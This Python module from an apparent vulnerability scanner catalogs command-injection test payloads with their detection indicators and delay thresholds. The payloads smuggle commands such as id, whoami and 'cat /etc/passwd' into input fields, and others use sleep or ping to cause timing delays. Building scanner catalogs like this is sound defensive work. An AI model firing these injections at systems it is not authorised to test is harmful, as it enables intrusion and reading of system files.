# -*- coding: utf-8 -*-
"""
Axiom-owned CMDI payload catalog (deterministic snapshot of Aimy
``tools.payload_engine`` at ``waf_name=None``, including YAML seed overrides).

The core detection algorithm is preserved; payload generation is the
peripheral input source that was contracted-adapted from the live Aimy engine
to an Axiom-owned deterministic catalog (same strategy as
``_sqli_payloads.py``). A single physical egress -- the injected canonical
``HttpTransport`` -- drives every payload.

Only the *non-OOB* CMDi axes are catalogued here:

  * ``output``  -- command-output indicators / OS patterns
  * ``time``    -- time-delay seeds with per-seed thresholds

The blind-OOB axis (``blind_oob``) is intentionally **excluded**: it belongs to
the deferred OOB capability (``A4-NEXT2`` ``DECISION=DEFERRED``) and is not part
of this canonical HTTP detector.

Invariant: no network I/O lives in this module -- it is a pure data catalog.
"""
from __future__ import annotations

from typing import Dict, List, Optional, Tuple

# ---------------------------------------------------------------------------
# Frozen CMDI output-injection payloads: (payload, indicator_or_None, None).
# Exact snapshot of Aimy ``generate("cmdi", "output", "all", None)`` (50).
# ---------------------------------------------------------------------------
_CMDI_OUTPUT_FROZEN: List[Tuple[str, Optional[str], Optional[object]]] = [
    (';\tid', 'uid=', None),
    (';\nid', 'uid=', None),
    (';\rid', 'uid=', None),
    ('|\tid', 'uid=', None),
    ('|\nid', 'uid=', None),
    ('|\rid', 'uid=', None),
    ('`\tid`', 'uid=', None),
    ('`\nid`', 'uid=', None),
    ('`\rid`', 'uid=', None),
    ('$(id)', 'uid=', None),
    (';\twhoami', None, None),
    (';\nwhoami', None, None),
    (';\rwhoami', None, None),
    ('|\twhoami', None, None),
    ('|\nwhoami', None, None),
    ('|\rwhoami', None, None),
    ('\n\tid', 'uid=', None),
    ('\n\nid', 'uid=', None),
    ('\n\rid', 'uid=', None),
    ("';\tid;'", 'uid=', None),
    ("';\nid;'", 'uid=', None),
    ("';\rid;'", 'uid=', None),
    ('";\tid;"', 'uid=', None),
    ('";\nid;"', 'uid=', None),
    ('";\rid;"', 'uid=', None),
    ('&\tid\t&', 'uid=', None),
    ('&\nid\n&', 'uid=', None),
    ('&\rid\r&', 'uid=', None),
    ('&&\tid', 'uid=', None),
    ('&&\nid', 'uid=', None),
    ('&&\rid', 'uid=', None),
    ('||\tid', 'uid=', None),
    ('||\nid', 'uid=', None),
    ('||\rid', 'uid=', None),
    (';\tcat\t/etc/passwd', 'root:', None),
    (';\ncat\n/etc/passwd', 'root:', None),
    (';\rcat\r/etc/passwd', 'root:', None),
    ('|\tcat\t/etc/passwd', 'root:', None),
    ('|\ncat\n/etc/passwd', 'root:', None),
    ('|\rcat\r/etc/passwd', 'root:', None),
    (';\techo\ttest123', 'test123', None),
    (';\necho\ntest123', 'test123', None),
    (';\recho\rtest123', 'test123', None),
    (';\tpwd', '/', None),
    (';\npwd', '/', None),
    (';\rpwd', '/', None),
    ('|\tdir', 'Directory:', None),
    ('|\ndir', 'Directory:', None),
    ('|\rdir', 'Directory:', None),
    (';\tuname\t-a', 'Linux', None),
]

# ---------------------------------------------------------------------------
# Frozen CMDI time-delay payloads: (payload, None, threshold).
# Exact snapshot of Aimy ``generate("cmdi", "time", "all", None)`` (48).
# ---------------------------------------------------------------------------
_CMDI_TIME_FROZEN: List[Tuple[str, Optional[str], float]] = [
    (';\tping\t-c\t3\t127.0.0.1', None, 2.5),
    (';\nping\n-c\n3\n127.0.0.1', None, 2.5),
    (';\rping\r-c\r3\r127.0.0.1', None, 2.5),
    ('|\tping\t-n\t3\t127.0.0.1', None, 2.5),
    ('|\nping\n-n\n3\n127.0.0.1', None, 2.5),
    ('|\rping\r-n\r3\r127.0.0.1', None, 2.5),
    (';\tsleep\t3', None, 2.5),
    (';\nsleep\n3', None, 2.5),
    (';\rsleep\r3', None, 2.5),
    ('|\tsleep\t3', None, 2.5),
    ('|\nsleep\n3', None, 2.5),
    ('|\rsleep\r3', None, 2.5),
    ('&\tsleep\t3\t&', None, 2.5),
    ('&\nsleep\n3\n&', None, 2.5),
    ('&\rsleep\r3\r&', None, 2.5),
    ('&&\ttimeout\t3', None, 2.5),
    ('&&\ntimeout\n3', None, 2.5),
    ('&&\rtimeout\r3', None, 2.5),
    ('`sleep\t3`', None, 2.5),
    ('`sleep\n3`', None, 2.5),
    ('`sleep\r3`', None, 2.5),
    ('$(sleep\t3)', None, 2.5),
    ('$(sleep\n3)', None, 2.5),
    ('$(sleep\r3)', None, 2.5),
    (';\tsleep\t5', None, 4.0),
    (';\nsleep\n5', None, 4.0),
    (';\rsleep\r5', None, 4.0),
    ('|\ttimeout\t/t\t3\t/no-break', None, 2.5),
    ('|\ntimeout\n/t\n3\n/no-break', None, 2.5),
    ('|\rtimeout\r/t\r3\r/no-break', None, 2.5),
    ('&\tping\t-n\t3\t127.0.0.1\t&', None, 2.5),
    ('&\nping\n-n\n3\n127.0.0.1\n&', None, 2.5),
    ('&\rping\r-n\r3\r127.0.0.1\r&', None, 2.5),
    (';\tping\t-c\t5\t127.0.0.1', None, 4.0),
    (';\nping\n-c\n5\n127.0.0.1', None, 4.0),
    (';\rping\r-c\r5\r127.0.0.1', None, 4.0),
    ('||\tsleep\t3', None, 2.5),
    ('||\nsleep\n3', None, 2.5),
    ('||\rsleep\r3', None, 2.5),
    (';\tsleep\t4', None, 3.0),
    (';\nsleep\n4', None, 3.0),
    (';\rsleep\r4', None, 3.0),
    (';\tping\t-c\t4\t127.0.0.1', None, 3.0),
    (';\nping\n-c\n4\n127.0.0.1', None, 3.0),
    (';\rping\r-c\r4\r127.0.0.1', None, 3.0),
    ('&\ttimeout\t4\t&', None, 3.0),
    ('&\ntimeout\n4\n&', None, 3.0),
    ('&\rtimeout\r4\r&', None, 3.0),
]


def generate_cmdi_output(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic CMDI output-injection payloads (``payload`` + optional
    ``indicator``). Frozen snapshot of Aimy ``generate("cmdi", "output",
    "all", waf_name)`` at ``waf_name=None``. ``waf_name`` is accepted for API
    parity with the Aimy ``generate`` contract (the frozen catalog already
    encodes the ``waf_name=None`` whitespace-variant expansion)."""
    del waf_name  # catalog is frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, indicator, _thr in _CMDI_OUTPUT_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        if indicator is not None:
            entry["indicator"] = indicator
        results.append(entry)
    return results


def generate_cmdi_time(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic CMDI time-delay payloads (``payload`` + ``threshold``).
    Frozen snapshot of Aimy ``generate("cmdi", "time", "all", waf_name)`` at
    ``waf_name=None``."""
    del waf_name  # catalog is frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, _ind, threshold in _CMDI_TIME_FROZEN:
        results.append({"payload": payload, "threshold": threshold})
    return results
